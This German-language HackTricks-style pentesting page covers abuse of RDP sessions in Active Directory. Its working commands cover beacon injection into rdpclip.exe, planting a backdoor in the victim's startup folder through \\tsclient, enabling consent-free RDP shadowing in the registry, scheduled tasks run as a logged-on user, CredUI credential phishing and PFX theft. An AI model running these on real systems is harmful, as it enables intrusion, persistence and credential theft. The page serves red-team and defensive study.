# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>Missbrauch von RDP-Sitzungen

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>RDP-Prozessinjektion

Wenn die **externe Gruppe** **RDP-Zugriff** auf einen **Computer** in der aktuellen Domäne hat, kann ein Angreifer, der diesen Computer kompromittiert, darauf warten, dass sich ein Gruppenmitglied verbindet.

Sobald sich der Benutzer über RDP verbindet, kann der **Angreifer in die Sitzung dieses Benutzers wechseln** und die Berechtigungen des Benutzers in der externen Domäne missbrauchen.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

Weitere **Möglichkeiten zum Stehlen von Sitzungen mit anderen Tools finden Sie** [**auf dieser Seite.**](../../network-services-pentesting/pentesting-rdp.md#session-stealing)

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Authentifizierungs-Relay zwischen Sitzungen

Eine **aktive Konsolen- oder RDP-Sitzung** eines Benutzers aus einer anderen Domäne ist ebenfalls ein Ansatzpunkt, wenn Sie auf demselben Host über eine Shell mit geringeren Berechtigungen verfügen. Eine sitzungsübergreifende DCOM-Aktivierung kann dazu führen, dass sich ein geeigneter COM-Server in dieser interaktiven Sitzung authentifiziert. Tools wie RemotePotato0 oder KrbRelay können diese Authentifizierung abfangen oder weiterleiten. Der angemeldete Benutzer muss kein Domänenadministrator sein: Ein eng begrenztes Verzeichnisrecht, etwa die Berechtigung zum Lesen eines von einer gMSA verwalteten Kennworts, kann für einen weiteren Wechsel ausreichen.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Ermitteln Sie zunächst die Sitzungs-ID und Identität mit `query user`, `qwinsta` oder der vorhandenen Sitzungsübersicht von winPEAS. Betrachten Sie diese als **Kandidaten**, nicht als Beweis für einen möglichen Relay-Pfad. Entscheidend sind die COM-Klasse, ihre Identitätswechsel- und Authentifizierungsstufen, die Zugänglichkeit der Sitzung, Firewall-/OXID-Routing, der Schutz des Zielprotokolls sowie die effektiven Rechte des angemeldeten Prinzipals. KrbRelay dokumentiert Beispiele für sitzungsübergreifendes LDAP, HTTP, SMB und NTLM, doch diese Pfade hängen von Version und Konfiguration ab. LDAP-Kanalbindung ist ein weiteres Relay-Hindernis auf der Zielseite. Insbesondere weist das RemotePotato0-Projekt darauf hin, dass sein ursprüngliches RPC-zu-LDAP-Angriffsszenario 2022 behoben wurde; Leiten Sie allein aus einer sichtbaren Sitzung nicht ab, dass ein LDAP-Relay erfolgreich ist.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

Wenn sich ein Benutzer per **RDP mit einem Computer verbindet** , auf dem ein **Angreifer** auf ihn **wartet** , kann der Angreifer einen **Beacon in die RDP-Sitzung des Benutzers einschleusen** . Wenn das **Opfer sein Laufwerk eingebunden hat** , während es sich per RDP verbindet, könnte der **Angreifer darauf zugreifen**.

In diesem Fall könnten Sie einfach den **ursprünglichen Computer des** **Opfers** **kompromittieren** , indem Sie eine **Hintertür** im **Autostartordner** ablegen.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>RDP-Schattenmodus

Wenn Sie auf einem Host, auf dem das Opfer bereits über eine **aktive RDP-Sitzung** verfügt, **lokaler Administrator** sind, können Sie möglicherweise **den Desktop anzeigen bzw. steuern, ohne das Kennwort zu stehlen oder LSASS auszulesen**.<sup>[[1]](#references)</sup>

Dies hängt von der Richtlinie für **die Schattensteuerung der Remotedesktopdienste** ab, die hier gespeichert ist:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Interessante Werte:

- `0`: Disabled
- `1`: `EnableInputNotify` (Steuerung, Zustimmung des Benutzers erforderlich)
- `2`: `EnableInputNoNotify` (Steuerung, **keine Zustimmung des Benutzers**)
- `3`: `EnableNoInputNotify` (nur Ansicht, Zustimmung des Benutzers erforderlich)
- `4`: `EnableNoInputNoNotify` (nur Ansicht, **keine Zustimmung des Benutzers**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

Dies ist besonders nützlich, wenn ein privilegierter Benutzer, der per RDP verbunden war, einen entsperrten Desktop, eine KeePass-Sitzung, eine MMC-Konsole, eine Browsersitzung oder eine Admin-Shell geöffnet zurückgelassen hat.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Geplante Aufgaben als angemeldeter Benutzer

Wenn Sie **lokaler Administrator** sind und der Zielbenutzer **derzeit angemeldet** ist, kann die Aufgabenplanung Code **als dieser Benutzer starten, ohne dessen Kennwort zu benötigen**.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Dadurch wird die bestehende Anmeldesitzung des Opfers zu einer Möglichkeit, Code auszuführen:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- Wenn der Benutzer **nicht angemeldet** ist, verlangt Windows normalerweise das Kennwort, um eine Aufgabe zu erstellen, die als dieser Benutzer ausgeführt wird.
- Wenn der Benutzer **angemeldet ist**, kann die Aufgabe den bestehenden Anmeldekontext wiederverwenden.
- Auf diese Weise lassen sich GUI-Aktionen ausführen oder Binärdateien innerhalb der Sitzung des Opfers starten, ohne LSASS anzutasten.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Missbrauch von CredUI-Eingabeaufforderungen in der Sitzung des Opfers

Sobald Sie **auf dem interaktiven Desktop des Opfers** Code ausführen können (beispielsweise über **Shadow RDP** oder **eine geplante Aufgabe, die als dieser Benutzer ausgeführt wird**), können Sie mithilfe der CredUI-APIs eine **echte Windows-Anmeldeaufforderung** anzeigen und die vom Opfer eingegebenen Anmeldedaten abfangen.<sup>[[1]](#references)</sup>

Relevante APIs:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Typischer Ablauf:

1. Eine Binärdatei in der Sitzung des Opfers starten.
2. Eine Aufforderung zur Domänenauthentifizierung anzeigen, die dem Branding der aktuellen Domäne entspricht.
3. Den zurückgegebenen Authentifizierungspuffer entpacken.
4. Die angegebenen Anmeldedaten überprüfen und optional wiederholt zur Eingabe auffordern, bis gültige Anmeldedaten eingegeben werden.

Dies ist für **Phishing direkt auf dem Host** nützlich, da die Eingabeaufforderung von den standardmäßigen Windows-APIs und nicht von einem gefälschten HTML-Formular angezeigt wird.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Eine PFX-Datei im Kontext des Opfers anfordern

Dieselbe Möglichkeit, **eine geplante Aufgabe als Benutzer auszuführen** , lässt sich nutzen, um **ein Zertifikat/eine PFX-Datei als das angemeldete Opfer** anzufordern. Dieses Zertifikat kann später für die **AD-Authentifizierung** als dieser Benutzer verwendet werden, sodass kein Kennwort gestohlen werden muss.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Ablauf auf hoher Ebene:

1. **Lokale Administratorrechte** auf einem Host erlangen, an dem das Opfer angemeldet ist.
2. Die Logik für Registrierung und Export mithilfe einer **geplanten Aufgabe** als Opfer ausführen.
3. Exportieren Sie die resultierende **PFX**.
4. Verwenden Sie die PFX für PKINIT bzw. die AD-Authentifizierung auf Zertifikatbasis.

Weitere Informationen zu nachfolgenden Angriffsmöglichkeiten finden Sie auf den Seiten zu AD CS:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [SensePost – Von flachen Netzwerken zu abgesicherten Domänen mit Tiering-Modellen](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – Optionen für `mstsc`-Schatten-Sitzungen](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec – Shadow-RDP-Plugin-PR #465](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec – Modul schtask_as](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec – PFX per geplanter Aufgabe anfordern, PR #908](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 – DCOM-Aktivierung sitzungsübergreifend und aktuelle Einschränkungen](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay – Beispiele für sitzungsübergreifende Relays und CLSID-Anforderungen](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft – Befehl „query session“](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft – Attribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft – LDAP-Kanalbindung und Relay-Schutz](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
